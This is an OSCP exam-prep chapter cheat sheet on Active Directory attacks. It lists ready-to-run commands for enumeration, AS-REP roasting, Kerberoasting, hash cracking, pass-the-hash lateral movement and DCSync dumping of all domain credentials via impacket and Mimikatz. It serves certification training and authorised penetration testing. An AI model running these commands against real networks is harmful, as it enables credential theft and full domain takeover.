# 13 — Active Directory Attacks — OSCP Scope

[← Back to index](README.md)

## Active Directory is Worth 40 Points — Master It

The OSCP exam includes an Active Directory set worth 40 points total. It must be **fully
compromised** to receive full points — partial AD compromise gives zero. The AD chain
typically involves: foothold on a workstation → lateral movement within AD → domain
controller compromise. Practice AS-REP roasting, Kerberoasting, Pass-the-Hash, and
BloodHound analysis.

## 13.1 Initial AD Enumeration

```bash
# From Kali with credentials
nxc smb 192.168.x.0/24 --shares
nxc smb DC_IP -u user -p pass --users
nxc smb DC_IP -u user -p pass --groups
impacket-lookupsid domain/user:pass@DC_IP

# BloodHound data collection
bloodhound-python -u user -p pass -d domain.local -ns DC_IP -c All

# OR 
nxc ldap DC01.domain.local -u user -p pass --bloodhound --collection All --dns-server DC_IP
```

```powershell
# From Windows machine (on domain)
.\SharpHound.exe -c All
Import-Module .\PowerView.ps1
Get-DomainUser | select name,description
Get-DomainUser -SPN
Get-DomainComputer -Unconstrained
Find-LocalAdminAccess
```

## 13.2 AS-REP Roasting

```bash
# Find accounts with pre-auth disabled (no creds needed)
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip DC_IP

# With valid credentials
impacket-GetNPUsers domain.local/user:pass -dc-ip DC_IP -request
```

```powershell
# From Windows (Rubeus)
.\Rubeus.exe asreproast /outfile:asrep.hash
```

```bash
# Crack
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

## 13.3 Kerberoasting

```bash
# From Kali
impacket-GetUserSPNs domain.local/user:pass -dc-ip DC_IP -request
impacket-GetUserSPNs domain.local/user:pass -dc-ip DC_IP -request -outputfile kerb.hash
```

```powershell
# From Windows (Rubeus)
.\Rubeus.exe kerberoast /outfile:kerb.hash

# From Windows (Invoke-Kerberoast)
Import-Module .\PowerView.ps1
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash
```

```bash
# Crack
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

## 13.4 Pass-the-Hash & Lateral Movement

```bash
# netexec PtH
nxc smb 192.168.x.0/24 -u Administrator -H 'NTLM_HASH' --continue-on-success

# impacket psexec / wmiexec / smbexec
impacket-psexec domain/Administrator@TARGET -hashes ':NTLM_HASH'
impacket-wmiexec domain/Administrator@TARGET -hashes ':NTLM_HASH'
impacket-smbexec domain/Administrator@TARGET -hashes ':NTLM_HASH'

# evil-winrm
evil-winrm -i TARGET -u Administrator -H 'NTLM_HASH'

# Overpass-the-Hash (get Kerberos ticket from NTLM hash)
impacket-getTGT domain.local/user -hashes ':NTLM_HASH' -dc-ip DC_IP
export KRB5CCNAME=user.ccache
impacket-psexec -k -no-pass domain.local/user@TARGET
```

## 13.5 DCSync & Domain Compromise

```bash
# DCSync — dump all domain hashes (requires DA or Replication rights)
impacket-secretsdump -just-dc domain.local/Administrator:pass@DC_IP
impacket-secretsdump -just-dc domain.local/Administrator@DC_IP -hashes ':NTLM'

# netexec NTDS dump
nxc smb DC_IP -u Administrator -p pass --ntds
```

```powershell
# Mimikatz DCSync
lsadump::dcsync /user:krbtgt
lsadump::dcsync /all /csv
```

```bash
# After dumping hashes — PtH to confirm admin
impacket-psexec domain/Administrator@DC_IP -hashes ':NTLM_HASH'
```

> For a much deeper treatment of AD attack chains (delegation, ACL abuse, persistence,
> forest/trust attacks), see the companion **AD Pentest CAPE Handbook**.

---

[← Prev: 12 — Password Attacks](13-password-attacks.md) | [Next: 14 — Pivoting & Port Redirection →](15-pivoting-and-port-redirection.md)
